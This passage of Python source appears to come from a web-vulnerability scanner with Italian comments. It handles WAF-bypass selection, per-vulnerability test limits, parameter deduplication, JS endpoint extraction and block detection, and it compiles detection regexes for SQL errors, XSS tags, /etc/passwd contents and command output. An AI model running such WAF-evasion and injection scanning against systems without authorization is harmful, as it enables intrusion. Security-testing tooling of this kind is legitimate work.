        # is also removed; `fusion/evasion.py::is_waf_block` (the live
        # callsite for origin discovery) stays. When #49 is re-opened the
        # bridge can be rebuilt from git history.

        # F5: vendor del WAF rilevato dal recon (es. 'cloudflare_waf'), iniettato
        # dalla fusione → payload anti-WAF noti per quel vendor in _collect_all_payloads.
        self.waf_vendor = None

        # Results storage
        self.results = {
            'target': target_url,
            'scan_time': time.strftime('%Y-%m-%d %H:%M:%S'),
            'technologies': {},
            'endpoints': [],
            'forms': [],
            'javascript_files': [],
            'api_endpoints': [],
            'interesting_files': [],
            'comments': [],
            'emails': [],
            'potential_vulnerabilities': defaultdict(list),
            'vulnerability_test_results': [],  # Store immediate test results
            'behavioral_analysis_results': []  # Store behavioral analysis results
        }

        # SQLite Learning System. ``learning_profile`` names a ProfileConfig
        # ('bounty', 'client', or a custom instance) that controls the time-
        # decay / cross-target weighting used in _calculate_weight. None
        # keeps the historical bounty defaults. ``engagement`` is a local
        # label shown in logs/output JSON; it is NEVER used as a prior key,
        # so switching engagements cannot leak client identity into the DB.
        self.learning_profile = learning_profile
        self.engagement = engagement
        if LEARNING_DB_AVAILABLE:
            self.learning_db = LearningDB(profile=learning_profile)
        else:
            self.learning_db = None
        self.scan_id = None
    
    def _sigint_handler(self, signum, frame):
        """Handle Ctrl+C: first press skips current test, second press (within 2s) quits"""
        now = time.time()
        if now - self._last_sigint_time < 2.0:
            # Double Ctrl+C within 2 seconds → hard quit
            print("\n\n  ⛔ Double Ctrl+C detected - stopping crawler...")
            self._restore_sigint_handler()
            raise KeyboardInterrupt
        self._last_sigint_time = now
        self._skip_current_test = True
        print("\n  ⏭️  Ctrl+C: skipping current test... (press again within 2s to quit)")

    def _install_sigint_handler(self):
        """Install custom SIGINT handler for skip support"""
        self._skip_current_test = False
        self._original_sigint_handler = signal.getsignal(signal.SIGINT)
        signal.signal(signal.SIGINT, self._sigint_handler)

    def _restore_sigint_handler(self):
        """Restore original SIGINT handler"""
        if self._original_sigint_handler is not None:
            signal.signal(signal.SIGINT, self._original_sigint_handler)
            self._original_sigint_handler = None

    def set_bypass_manager(self, bypass_manager):
        """Set the bypass manager for the crawler"""
        self.bypass_manager = bypass_manager
        
        # Pass technology stack to behavioral engine
        if bypass_manager and bypass_manager.technology_stack:
            self.behavioral_engine.set_technology_hints(bypass_manager.technology_stack)
            
            # Update results with technology from bypass file
            self.results['technologies'].update({
                'infrastructure': bypass_manager.infrastructure,
                'stack': bypass_manager.technology_stack
            })
        
        if self.verbose and bypass_manager and bypass_manager.validated_bypasses:
            print(f"🔧 Bypass Manager initialized with {len(bypass_manager.validated_bypasses)} validated bypasses")
            print(f"📊 Technology Stack: {bypass_manager.technology_stack}")

    # Tassonomia bypass (2026-12-06): i bypass prodotti dal traceroute
    # (discrepancy engine) sono TUTTI di tipo PATH/ACCESSO — servono a scavalcare
    # un 403/401 su una path (e per le IDOR), NON a trasformare un payload. La
    # WAF-evasion dei PUNTI DI INIEZIONE è invece PAYLOAD-level ed è gestita da un
    # meccanismo separato: i vendor packs in _collect_all_payloads (Source-0) +
    # il mutation engine (riscrivono IL PAYLOAD, non la path, e si ritestano sullo
    # stesso endpoint). Quindi nessun bypass di path è un veicolo di iniezione:
    # tutti access-only (set()) → skippati nel vuln scanner. Restano usati nel
    # crawl path (403 retry), che prova sempre tutti i bypass ignorando questa mappa.
    #
    # Perché NON riusarli come veicolo di payload (provato live su Juice Shop):
    # il bypass codifica un TARGET URL concreto (es. /api/users), non una tecnica
    # generalizzabile → riapplicato su un altro endpoint degenera in no-op
    # (Nested/Encoding: suffisso vuoto) o dirottamento (Method/Anchor → /api/users).
    #
    # set() = access-only (skip nel vuln scanner).  None = (storico) tutti.
    _BYPASS_VULN_COMPAT = {
        'Method Confusion':            set(),   # solo accesso, non iniezione
        'Protocol Confusion':          set(),   # solo accesso, non iniezione
        'Nested Encoding':             set(),   # path-encoding: evasione LFI è payload-level
        'Encoding Confusion':          set(),   # path-encoding: idem
        'Path Normalization':          set(),   # path-level, non payload
        'Header Confusion':            set(),   # accesso via header, non payload
        'Anchor Tag Mutation':         set(),   # dirottava la richiesta su /api/users
        'Content-Type Confusion':      set(),   # accesso via header, non payload
        'Advanced Statistical Bypass': set(),   # request-level, non riscrive il payload
        'Semantic Evolutionary Bypass': set(),
        'Graph Optimized Bypass':      set(),
    }

    def _unique_bypasses_for_vuln(self, vuln_type: str) -> list:
        """Return one bypass per technique type, filtered by vuln compatibility.

        Multiple bypass objects of the same type (e.g. Nested Encoding with
        %2500.md and %2500.pdf) represent the same underlying technique — if the
        WAF blocks one it blocks all, so testing duplicates wastes requests.
        We keep the first representative per type.
        """
        if not self.bypass_manager:
            return []
        seen_types: set = set()
        result = []
        for bypass in self.bypass_manager.validated_bypasses:
            btype = bypass.get('type', '')
            if btype in seen_types:
                continue
            if not self._bypass_compatible_with_vuln(bypass, vuln_type):
                continue
            seen_types.add(btype)
            result.append(bypass)
        return result

    def _bypass_compatible_with_vuln(self, bypass: dict, vuln_type: str) -> bool:
        """Return True only if this bypass is a PAYLOAD-injection vehicle for vuln_type.

        I bypass del traceroute sono tecniche di PATH/ACCESSO (method/encoding/path
        confusion, anchor-tag): scavalcano un 403 su una path, non riscrivono un
        payload. La WAF-evasion dei punti di iniezione è payload-level (vendor packs
        + mutation engine), un meccanismo separato — non questi bypass. Quindi di
        default un bypass NON è un veicolo di iniezione (access-only → skip).

        Un tipo esplicitamente mappato a None resta 'tutti' (retrocompatibilità);
        un tipo SCONOSCIUTO (es. derivato on-demand con etichetta nuova) è
        access-only per default — non più 'compatibile con tutti' — così non
        rientra per sbaglio nel loop dei payload.
        """
        compat = self._BYPASS_VULN_COMPAT.get(bypass.get('type', ''), set())
        if compat is None:          # storico: compatibile con tutti
            return True
        if not compat:              # set() o tipo sconosciuto → access-only, skip
            return False
        return vuln_type in compat

    # Limiti dinamici per tipo di vulnerabilità
    # Vuln critiche (RCE, SQLi) meritano più test su URL diversi
    DYNAMIC_LIMITS_BY_VULN_TYPE = {
        'rce': 30,       # Critico - testare su molti endpoint
        'sqli': 28,      # Critico - testare su molti endpoint
        'xxe': 25,       # Alto impatto
        'ssti': 25,      # Alto impatto
        'lfi': 25,       # Alto impatto
        'ldapi': 22,     # Medio-alto
        'xpath': 22,     # Medio-alto
        'open_redirect': 20,  # Medio
        'crlf': 18,      # Medio
        'csrf': 15,      # Medio-basso (spesso falsi positivi)
        'xss': 15,       # Più comune, meno test necessari per param
    }

    # Default per tipi non elencati
    DEFAULT_MAX_TESTS = 20

    def _calculate_dynamic_limit(self, vuln_type, confidence=None):
        """
        Calcola il limite dinamico di test per parametro basandosi su:
        1. Tipo di vulnerabilità (critiche → più test)
        2. Confidence della predizione (alta → più test)
        3. Dimensione del sito (più endpoint → limiti più alti proporzionalmente)

        Returns:
            int: numero massimo di URL su cui testare questo param+vuln
        """
        # Base limit dal tipo di vulnerabilità — dinamico da SQLite se disponibile (TASK 4.4)
        _static_base = self.DYNAMIC_LIMITS_BY_VULN_TYPE.get(
            vuln_type, self.DEFAULT_MAX_TESTS
        )
        if self.learning_db:
            base_limit = int(self.learning_db.get_prior(
                f'crawler.vuln_limit.{vuln_type}.{_hash_target(self.target_url)}',
                static_fallback=float(_static_base)
            ))
        else:
            base_limit = _static_base

        # Confidence boost: alta confidence → più test — moltiplicatori dinamici (TASK 4.9)
        if confidence is not None:
            if self.learning_db:
                mult_high = self.learning_db.get_prior(
                    f'crawler.confidence_mult.high.{vuln_type}', static_fallback=1.3
                )
                mult_mid = self.learning_db.get_prior(
                    f'crawler.confidence_mult.mid.{vuln_type}', static_fallback=1.15
                )
                mult_low = self.learning_db.get_prior(
                    f'crawler.confidence_mult.low.{vuln_type}', static_fallback=0.7
                )
            else:
                mult_high, mult_mid, mult_low = 1.3, 1.15, 0.7

            if confidence >= 80:
                base_limit = int(base_limit * mult_high)
            elif confidence >= 65:
                base_limit = int(base_limit * mult_mid)
            elif confidence < 45:
                base_limit = int(base_limit * mult_low)

        # Site size scaling: siti grandi hanno più endpoint da coprire
        total_endpoints = len(self.endpoints) if hasattr(self, 'endpoints') else 0
        if total_endpoints > 100:
            # Siti grandi: scala leggermente il limite (max +50%)
            scale_factor = min(1.5, 1.0 + (total_endpoints - 100) / 500)
            base_limit = int(base_limit * scale_factor)
        elif total_endpoints < 10:
            # Siti piccoli: testa quasi tutto, nessuna riduzione
            base_limit = max(base_limit, 25)

        return base_limit

    def should_test_parameter(self, param_name, vuln_type, url=None,
                              max_tests_per_param=None, confidence=None,
                              param_value=None):
        """
        Verifica se un parametro dovrebbe essere testato per una specifica vulnerabilità.

        Implementa deduplicazione intelligente con limiti DINAMICI:
        - Limite base per tipo di vulnerabilità (RCE/SQLi: 28-30, XSS: 15)
        - Boost per alta confidence (+30% se >= 80)
        - Scaling per dimensione sito (siti grandi → limiti proporzionali)
        - Evita di testare lo stesso parametro per la stessa vuln su URL identici
        - Permette di testare un parametro su un numero limitato di URL diversi

        Args:
            param_name: Nome del parametro
            vuln_type: Tipo di vulnerabilità (xss, sqli, lfi, etc.)
            url: URL dove è stato trovato il parametro (opzionale)
            max_tests_per_param: Override manuale del limite (None = calcolo dinamico)
            confidence: Confidence della predizione (0-100, per calcolo dinamico)
            param_value: Valore concreto del parametro — passato SOLO per
                path-segment params (``path_id_N`` / ``path_uuid_N`` / ...).
                Il label è una nostra etichetta sintetica per la posizione;
                il vero target di ogni singolo test è il valore del segmento
                (``/g/594`` vs ``/g/500064`` sono due ID di categoria diversi,
                potenzialmente due handler/authz diversi, sicuramente due
                payoff IDOR diversi). Con ``param_value`` diverso il counter
                di dedup parte da zero, così il saturarsi del label non
                cancella la copertura sugli altri valori. Lascia ``None``
                per i parametri query/body: la semantica storica
                (dedup per ``(name, vuln_type)``) è quella giusta lì.

        Returns:
            True se il parametro dovrebbe essere testato, False altrimenti
        """
        # Normalizza il tipo di vulnerabilità
        vuln_type = vuln_type.lower().strip()

        # Crea chiave unica per parametro+vulnerabilità(+valore quando serve).
        # Per path-segment params ``param_value`` è il valore del segmento, che
        # separa target che altrimenti collidono sul label sintetico.
        key = (param_name, vuln_type, param_value)

        # Se non è mai stato testato, testalo
        if key not in self.tested_params_vulns:
            return True

        # Se è stato testato ma non abbiamo l'URL, assumiamo che non debba essere ritestato
        if url is None:
            return False

        # Normalizza l'URL (rimuove parametri query e fragment per confronto)
        parsed = urlparse(url)
        normalized_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        tested_urls = self.tested_params_vulns[key]

        # Se è già stato testato su questo URL, skippa
        if normalized_url in tested_urls:
            if self.verbose:
                logger.debug(f"⏭️  Skipping {param_name} ({vuln_type}) - already tested on {normalized_url}")
            return False

        # Calcola limite dinamico (o usa override manuale)
        effective_limit = max_tests_per_param if max_tests_per_param is not None else self._calculate_dynamic_limit(vuln_type, confidence)

        # Se è stato testato su troppi URL diversi, skippa (evita loop)
        if len(tested_urls) >= effective_limit:
            if self.verbose:
                logger.debug(f"⏭️  Skipping {param_name} ({vuln_type}) - already tested on {len(tested_urls)}/{effective_limit} URLs")
            return False

        return True

    def mark_parameter_tested(self, param_name, vuln_type, url=None,
                              param_value=None):
        """
        Marca un parametro come testato per una specifica vulnerabilità.

        Args:
            param_name: Nome del parametro
            vuln_type: Tipo di vulnerabilità testata
            url: URL dove è stato testato (opzionale)
            param_value: Valore concreto per il dedup path-segment — deve
                corrispondere al ``param_value`` passato a
                :meth:`should_test_parameter`. Vedi quella docstring per il
                razionale.
        """
        vuln_type = vuln_type.lower().strip()
        key = (param_name, vuln_type, param_value)

        if key not in self.tested_params_vulns:
            self.tested_params_vulns[key] = set()

        if url:
            parsed = urlparse(url)
            normalized_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
            self.tested_params_vulns[key].add(normalized_url)

            if self.verbose:
                logger.debug(f"✅ Marked {param_name} ({vuln_type}) as tested on {normalized_url}")

    @staticmethod
    def _dedup_param_value(param):
        """Return the value that disambiguates a path-segment param for
        dedup, or ``None`` for query/body params. Centralized so every
        call site uses the same rule: path → value_sample; else → None."""
        if param.get('location') == 'path':
            v = param.get('value_sample')
            if v is not None:
                return str(v)
        return None

    def _compile_regex_patterns(self):
        """
        Compila tutte le regex usate frequentemente per evitare ricompilazione.

        Le regex vengono compilate una volta durante __init__ e riutilizzate.
        Migliora performance di ~15-20% in detection methods.
        """
        # Regex per XSS detection
        self.xss_patterns = {
            'script_tag': re.compile(r'<script[^>]*>', re.I),
            'javascript_protocol': re.compile(r'javascript:', re.I),
            'event_handler': re.compile(r'on\w+\s*=', re.I),
            'img_tag': re.compile(r'<img[^>]*>', re.I),
            'svg_tag': re.compile(r'<svg[^>]*>', re.I),
            'iframe_tag': re.compile(r'<iframe[^>]*>', re.I),
            'object_tag': re.compile(r'<object[^>]*>', re.I),
            'embed_tag': re.compile(r'<embed[^>]*>', re.I),
        }

        # Regex per SQL injection detection
        self.sqli_patterns = [
            re.compile(r'SQL syntax.*MySQL', re.I),
            re.compile(r'Warning.*mysql_', re.I),
            re.compile(r'MySQLSyntaxErrorException', re.I),
            re.compile(r'valid MySQL result', re.I),
            re.compile(r'PostgreSQL.*ERROR', re.I),
            re.compile(r'Warning.*\Wpg_', re.I),
            re.compile(r'valid PostgreSQL result', re.I),
            re.compile(r'PSQLException', re.I),
            re.compile(r'Driver.*SQL[\s\-\_]*Server', re.I),
            re.compile(r'OLE DB.*SQL Server', re.I),
            re.compile(r'SQLServer JDBC Driver', re.I),
            re.compile(r'SqlException', re.I),
            re.compile(r'Unclosed quotation mark', re.I),
            re.compile(r'Oracle.*Driver', re.I),
            re.compile(r'Warning.*oci_', re.I),
            re.compile(r'OracleException', re.I),
            re.compile(r'SQLite.*Exception', re.I),
            re.compile(r'System.Data.SQLite.SQLiteException', re.I),
            re.compile(r'Warning.*sqlite_', re.I),
            re.compile(r'SQL\s*command\s*not\s*properly\s*ended', re.I),
            re.compile(r'Query\s*failed', re.I),
            re.compile(r'syntax error at or near', re.I),
            re.compile(r"You have an error in your SQL syntax", re.I),
            re.compile(r'mysqldump', re.I),
            re.compile(r'Oracle.*Parser', re.I),
            re.compile(r'unrecognized token', re.I),
            re.compile(r'mysql_fetch_array\(\)', re.I),
            re.compile(r'mysqli::query\(\)', re.I),
            re.compile(r'pg_exec\(\)', re.I),
        ]

        # Regex per LFI detection - SOLO pattern specifici per evitare FP
        # Questi pattern DEVONO essere specifici per contenuto di file di sistema
        self.lfi_patterns = [
            # /etc/passwd - formato completo con shell
            re.compile(r'root:[x\*]:0:0:[^:]*:[^:]*:/bin/\w+', re.M),
            re.compile(r'daemon:[x\*]:1:1:', re.M),
            re.compile(r'nobody:[x\*]:65534:65534:', re.M),
            # Windows boot.ini - con contenuto tipico
            re.compile(r'\[boot\s*loader\]\s*\r?\n\s*timeout\s*=', re.I | re.M),
            re.compile(r'multi\(0\)disk\(0\)rdisk\(0\)', re.I | re.M),
            # Apache config - SOLO se contiene direttive complete
            re.compile(r'^<VirtualHost\s+[\*\d\.]+:\d+>', re.I | re.M),
            # Windows dir output
            re.compile(r'Volume\s+Serial\s+Number\s+is\s+[A-F0-9]{4}-[A-F0-9]{4}', re.I | re.M),
            re.compile(r'Directory\s+of\s+[A-Z]:\\', re.I | re.M),
        ]

        # Regex per RCE detection - SOLO output specifico di comandi
        self.rce_patterns = [
            # id command output - formato completo
            re.compile(r'uid=\d+\(\w+\)\s+gid=\d+\(\w+\)', re.M),
            # uname -a output
            re.compile(r'Linux\s+\S+\s+\d+\.\d+\.\d+[^\s]*\s+#\d+', re.M),
            # Windows ver output
            re.compile(r'Microsoft\s+Windows\s+\[Version\s+\d+\.\d+\.\d+', re.I | re.M),
            # ps output header
            re.compile(r'^\s*PID\s+TTY\s+TIME\s+CMD\s*$', re.M),
            # ping output
            re.compile(r'\d+\s+bytes\s+from\s+[\d\.]+:.*ttl=\d+', re.I | re.M),
        ]

        # Regex per safe context check
        self.safe_context_patterns = {
            'html_comment': re.compile(r'<!--[\s\S]*?-->'),
            'js_line_comment': re.compile(r'//.*$', re.M),
            'js_block_comment': re.compile(r'/\*[\s\S]*?\*/', re.S),
            'cdata': re.compile(r'<!\[CDATA\[[\s\S]*?\]\]>', re.I | re.S),
        }

        logger.debug("✅ Regex patterns compiled successfully")

    def cleanup(self):
        """
        Pulizia risorse prima della chiusura.

        Chiude connessioni HTTP, svuota cache, logga statistiche finali.
        Chiamare questo metodo al termine della scansione per evitare memory leak.
        """
        try:
            # Log statistiche finali
            if hasattr(self, 'performance_monitor'):
                self.performance_monitor.log_stats(prefix="Final Stats")

            # Stage-2 observability: how often the LearningDB actually
            # overrode a static prior on this scan. Zero dynamic hits with
            # a non-default profile usually means the priors_snapshot
            # cache is empty for this target — expected on a first run.
            if self.learning_db is not None:
                ps = self.learning_db.get_prior_stats()
                if ps['total'] > 0:
                    logger.info(
                        "LearningDB priors: %d dynamic / %d fallback "
                        "(hit rate %.1f%%), profile=%s",
                        ps['dynamic'], ps['fallback'],
                        ps['hit_rate'] * 100.0,
                        self.learning_db.describe_profile(),
                    )

            # Chiudi sessione HTTP
            if hasattr(self, 'session'):
                self.session.close()
                logger.debug("HTTP session closed")

            # Svuota cache
            if hasattr(self, 'behavioral_engine') and hasattr(self.behavioral_engine, 'cache'):
                self.behavioral_engine.cache.clear()
                logger.debug("Behavioral cache cleared")

            # Svuota results per liberare memoria
            if hasattr(self, 'results'):
                self.results.clear()

            # Svuota queue
            if hasattr(self, 'url_queue'):
                while not self.url_queue.empty():
                    try:
                        self.url_queue.get_nowait()
                    except queue.Empty:
                        break

            logger.info("✅ Cleanup completed successfully")

        except Exception as e:
            logger.error(f"Error during cleanup: {e}", exc_info=True)

    def __del__(self):
        """
        Destructor - chiama cleanup quando oggetto viene distrutto.

        Garantisce che le risorse vengano rilasciate anche se cleanup()
        non viene chiamato esplicitamente.
        """
        try:
            self.cleanup()
        except:
            # Ignora errori nel destructor per evitare problemi durante shutdown
            pass

    def _rotate_user_agent(self):
        """Rotate User-Agent for each request"""
        self.session.headers.update({
            'User-Agent': random.choice(self.user_agents),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'DNT': '1',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
    
    def normalize_url(self, url):
        """Normalize URL to avoid duplicates"""
        # Remove fragment
        url = url.split('#')[0]
        # Remove trailing slash
        url = url.rstrip('/')
        # Sort query parameters
        parsed = urlparse(url)
        if parsed.query:
            params = sorted(parse_qs(parsed.query).items())
            query = urllib.parse.urlencode(params, doseq=True)
            url = urllib.parse.urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, query, ''
            ))
        return url
    
    def resolve_initial_redirects(self):
        """Resolve initial redirects to get the actual target URL"""
        try:
            # Follow redirects for the initial URL
            response = self.session.get(self.target_url, timeout=15, verify=False, allow_redirects=True)
            final_url = response.url
            
            if final_url != self.target_url:
                logger.info(f"Target URL redirected: {self.target_url} → {final_url}")
                self.target_url = final_url.rstrip('/')
                self.parsed_url = urlparse(self.target_url)
                
            return True
        except Exception as e:
            logger.error(f"Failed to resolve initial URL: {e}")
            return False
    
    def print_scan_config(self, *, rps=None, endpoints_file=None,
                          wordlist_base=None, found_dirs=None, extra_rows=None):
        """Specchietto 'Scan configuration' — SORGENTE UNICA, usata sia dal main
        del crawler sia dalla pipeline fusa (parità, nessuna divergenza).
        `extra_rows`: righe aggiuntive (es. stack/WAF del recon nella fusione)."""
        rfi_ssrf = self._vuln_type_enabled('rfi') or self._vuln_type_enabled('ssrf')
        if not getattr(self, '_oob_available', False):
            oob_status = 'unavailable'
        elif not rfi_ssrf:
            oob_status = 'off (rfi/ssrf not in scope)'
        else:
            oob_status = 'available (interactsh-client)'
        evt = getattr(self, 'enabled_vuln_types', None)
        testing = ', '.join(sorted(evt)) if evt else 'all vulnerability types'
        scope = (f"path-scope: {self._scope_prefix()}"
                 if getattr(self, 'path_scope', False) else 'full host')
        rps_txt = 'unlimited' if (rps is None or rps <= 0) else f"{rps:g} req/s"
        _WIDTH = 60
        _title = " Scan configuration "

        def _row(label, value):
            print(f"  │ {label:<11} {value}")

        # Issue #88: expose the suite version in the scan-config box too,
        # same as the traceroute banner. One source of truth: core.__version__.
        try:
            from core import __version__ as _suite_version
        except Exception:
            _suite_version = '?'
        print(f"\n  ┌─{_title}" + "─" * (_WIDTH - 1 - len(_title)))
        _row('Version', _suite_version)
        _row('Target', self.target_url)
        _row('Results', getattr(self, 'results_dir', '?'))
        for label, value in (extra_rows or []):
            _row(label, value)
        _row('OOB', oob_status)
        _row('Testing', testing)
        _row('Scope', scope)
        auth_cfg = getattr(getattr(self, 'auth_manager', None), 'auth_config', None)
        if auth_cfg:
            at = auth_cfg.get('type', 'unknown')
            au = auth_cfg.get('username')
            _row('Auth', f"{at} (user: {au})" if au else at)
        if endpoints_file:
            _row('Seed file', endpoints_file)
        _row('Throughput', f"{rps_txt} · {getattr(self, '_probe_workers', 5)} workers")
        if getattr(self, 'debug_logger', None):
            _row('Debug', str(self.debug_logger.output_file))
        if found_dirs:
            _row('Wordlists', f"{wordlist_base}")
            _row('', ', '.join(found_dirs))
        print("  └" + "─" * _WIDTH + "\n")

    def _scope_prefix(self):
        """Path prefix for --path-scope: the start URL's directory.

        /reflected/index.html -> /reflected/ ; /reflected/ -> /reflected/ ;
        a bare /reflected -> / (whole host, i.e. effectively no restriction).
        """
        base_path = self.parsed_url.path or '/'
        if not base_path.endswith('/'):
            base_path = base_path.rsplit('/', 1)[0] + '/'
        return base_path

    def is_valid_url(self, url):
        """Check if URL should be crawled"""
        parsed = urlparse(url)
        
        # Check if same domain
        if parsed.netloc != self.parsed_url.netloc:
            return False

        # Path-scope: stay under the start URL's path prefix (--path-scope).
        if getattr(self, 'path_scope', False):
            prefix = self._scope_prefix()
            path = parsed.path or '/'
            if path != self.parsed_url.path and not path.startswith(prefix):
                return False

        # Skip static file types (non-injectable resources)
        # NOTE: .js files are NOT skipped - they are analyzed for API endpoints and vulnerabilities
        skip_extensions = [
            '.jpg', '.jpeg', '.png', '.gif', '.pdf', '.zip', '.exe',
            '.css', '.svg', '.ico', '.woff', '.woff2', '.ttf', '.eot',
            '.mp3', '.mp4', '.avi', '.mov', '.webm', '.webp',
            '.map', '.min.css'
        ]
        url_lower = url.lower().split('?')[0]  # Ignore query params for extension check
        if any(url_lower.endswith(ext) for ext in skip_extensions):
            return False
        
        # Skip logout URLs
        if 'logout' in url.lower() or 'signout' in url.lower():
            return False

        return True

    def _looks_like_malformed_href(self, cand: str) -> bool:
        """True iff the href is obviously broken template output and never
        a navigable URL: embedded quotes, angle brackets, spaces, control
        chars, encoded quote sequences, or a nested ``://`` after the first
        scheme. These generated 500s at scale on IKEA / Juice Shop runs
        when extraction forwarded strings like
        ``/api/"https://twitter.com/x"`` to the crawl queue.

        Issue #72: broader filter is ``_plausible_api_path`` which also
        rejects external hosts — that's correct for JS-extracted API
        candidates but WRONG for HTML <a href> extraction where external
        links (.com, .org, …) are legitimate anchor destinations.
        """
        if len(cand) > 1024 or ' ' in cand:
            return True
        if any(b in cand for b in ('"', "'", '`', '\\', '<', '>')):
            return True
        low = cand.lower()
        if any(b in low for b in ('%22', '%5c', '%3c', '%3e')):
            return True
        # /api/"https://... style: valid href has at most one scheme:// prefix
        if low.count('://') > 1:
            return True
        # Relative path with a scheme embedded mid-way (e.g. /api/http://x)
        # — a legitimate relative href never contains '://' at all.
        if cand.startswith('/') and '://' in low:
            return True
        return False

    def _plausible_api_path(self, cand: str) -> bool:
        """Discard junk candidates that would poison URL discovery: an API
        route never contains an encapsulated URL, quotes, spaces or a host
        (noise like ``/api/"https://twitter.com/x"`` from Juice-Shop-style
        bundles that generated hundreds of 500s in IKEA / Juice Shop runs).

        Issue #72: promoted from a local function inside
        ``extract_urls_from_js`` to a class method, and paired with
        ``_looks_like_malformed_href`` for the HTML extraction path.
        """
        low = cand.lower()
        if len(cand) > 256 or ' ' in cand:
            return False
        if any(b in cand for b in ('"', "'", '`', '\\', '<', '>')):
            return False
        if any(b in low for b in ('%22', '%5c', '%3c', '%3e')):
            return False
        path_only = low.split('?', 1)[0]
        if '://' in path_only or 'www.' in path_only:
            return False
        if any(t in path_only for t in ('.com', '.org', '.net', '.io', '.shop', '.info', '.pdf', '.md')):
            return False
        return True

    def extract_urls_from_js(self, js_content, base_url):
        """Extract API endpoints and URLs from JavaScript (SPA bundles included).

        Captures ABSOLUTE API paths (/api, /rest, /graphql, /vN) and any
        absolute path carrying a query string (e.g. "/rest/products/search?q="),
        plus fetch/axios/ajax/XHR call targets. JS template interpolation
        (``${...}``) is replaced with a benign ``test`` value so a captured
        ``/x?q=${t}`` becomes a testable ``/x?q=test``.

        Angular/SPA bundles build the API URL as a template/concat fragment
        (``${this.hostServer}/rest/..`` or ``this.host + "/rest/.."``), so the
        opening quote is NOT immediately before the ``/``. The API-path pattern
        is therefore NOT quote-anchored: it captures the ``/rest/..`` / ``/api/..``
        fragment wherever it sits. ``${host}`` is the SAME origin, so the embedded
        absolute path resolves correctly against the target — this is what makes
        Juice Shop's ``/rest/products/search?q=`` discoverable. Truly relative
        leaves (no ``/rest`` literal) are still skipped. Every candidate is gated
        by is_valid_url (host + --path-scope).
        """
        urls = set()
        patterns = [
            # Absolute API paths — NOT quote-anchored, so a `/rest/..` fragment
            # preceded by a ${host} interpolation or string concat is captured
            # (Angular builds `${this.hostServer}/rest/products/search?q=${t}`).
            # The /api|/rest|/graphql|/vN prefix is distinctive enough to keep
            # false positives low; `,;` end the match so adjacent code is excluded.
            r'(/(?:api|rest|graphql|v\d+)/[^"\'`\s\\),;]*)',   # absolute API paths
            r'["\'`](/[^"\'`\s\\)]*\?[A-Za-z0-9_]+=[^"\'`\s\\)]*)',  # absolute path + query
            r'["\'`](/(?:api|rest|graphql|v\d+)/[^"\'`\s\\)]*)["\'`]',  # quoted literal API path
            r'fetch\(\s*["\'`]([^"\'`]+)["\'`]',
            r'axios\.\w+\(\s*["\'`]([^"\'`]+)["\'`]',
            # Angular HttpClient / axios verbs: this.http.get("/rest/..").
            r'\.(?:get|post|put|patch|delete)\(\s*["\'`]([^"\'`]+)["\'`]',
            r'\.ajax\(\s*\{[^}]*url:\s*["\'`]([^"\'`]+)["\'`]',
            r'\.open\(\s*["\'][A-Za-z]+["\']\s*,\s*["\'`]([^"\'`]+)["\'`]',  # XHR
        ]

        for pattern in patterns:
            for match in re.findall(pattern, js_content):
                cand = match if isinstance(match, str) else match[0]
                if not cand:
                    continue
                # Only absolute URLs / absolute paths (relative SPA-base paths
                # resolve wrongly against the bundle URL).
                if not (cand.startswith('/') or cand.startswith(('http://', 'https://'))):
                    continue
                cand = re.sub(r'\$\{[^}]*\}', 'test', cand)   # neutralise JS templates
                if not self._plausible_api_path(cand):
                    continue
                try:
                    url = urljoin(base_url, cand)
                except Exception:
                    continue
                if self.is_valid_url(url):
                    urls.add(url)
        return urls
    
    def _queue_url(self, url, depth):
        """Non-blocking queue add. Skips already-visited or queued URLs."""
        normalized = self.normalize_url(url)
        if normalized in self.visited_urls:
            return False
        try:
            self.url_queue.put_nowait((url, depth))
            return True
        except queue.Full:
            logger.debug(f"Queue full (maxsize={self.url_queue.maxsize}), skipping: {url}")
            return False

    def _check_scan_timeout(self):
        """Controlla se lo scan ha superato il tempo massimo."""
        if self._scan_start_time is None:
            return False
        elapsed = time.time() - self._scan_start_time
        if elapsed > self.max_runtime:
            logger.warning(f"Global scan timeout: {elapsed:.0f}s > {self.max_runtime}s limit")
            if self.verbose:
                print(f"\n⏰ Scan timeout raggiunto ({elapsed:.0f}s), interruzione...")
            return True
        return False

    def _track_response_status(self, status_code):
        """Traccia i codici di stato per WAF/block detection globale.
        Ritorna True se lo scan deve continuare, False se deve fermarsi."""
        if status_code in (403, 429, 503):
            self._consecutive_blocks += 1
            self._total_blocks += 1

            # Soglia rallentamento: rallenta automaticamente
            if self._consecutive_blocks == self._BLOCK_DETECTION_THRESHOLD:
                self._waf_detected = True
                old_rate = self.rate_limiter.rate
                new_rate = max(1, old_rate / 2)
                self.rate_limiter.set_rate(new_rate)
                logger.warning(
                    f"WAF/block detected: {self._consecutive_blocks} consecutive {status_code}s. "
                    f"Rate reduced: {old_rate:.1f} → {new_rate:.1f} req/s"
                )
                if self.verbose:
                    print(f"\n🛡️  WAF detected! Rate ridotto a {new_rate:.1f} req/s")

            # Soglia abort: troppi blocchi consecutivi → abort scan
            if self._consecutive_blocks >= self._BLOCK_ABORT_THRESHOLD:
                logger.error(
                    f"WAF/block abort: {self._consecutive_blocks} consecutive blocks. "
                    f"Target is actively blocking requests."
                )
                if self.verbose:
                    print(f"\n🚫 Target sta bloccando attivamente ({self._consecutive_blocks} blocchi). Abort.")
                return False
        else:
            # Reset blocchi consecutivi su risposta OK
            if self._consecutive_blocks > 0:
                self._consecutive_blocks = 0
                # Se eravamo in WAF mode, ripristina gradualmente il rate
                if self._waf_detected:
                    current_rate = self.rate_limiter.rate
                    restored_rate = min(5, current_rate * 1.5)
                    self.rate_limiter.set_rate(restored_rate)
                    if restored_rate >= 5:
                        self._waf_detected = False
                        logger.info("WAF detection cleared, rate restored to normal")

        return True

    def _track_global_error(self):
        """Incrementa contatore errori globali. Ritorna False se va abortito."""
        self._global_error_count += 1
        if self._global_error_count >= self._GLOBAL_ERROR_ABORT_THRESHOLD:
            logger.error(
                f"Global error threshold: {self._global_error_count} errors. Aborting scan."
            )
            if self.verbose:
                print(f"\n❌ Troppi errori globali ({self._global_error_count}), abort scan.")
            return False
        return True

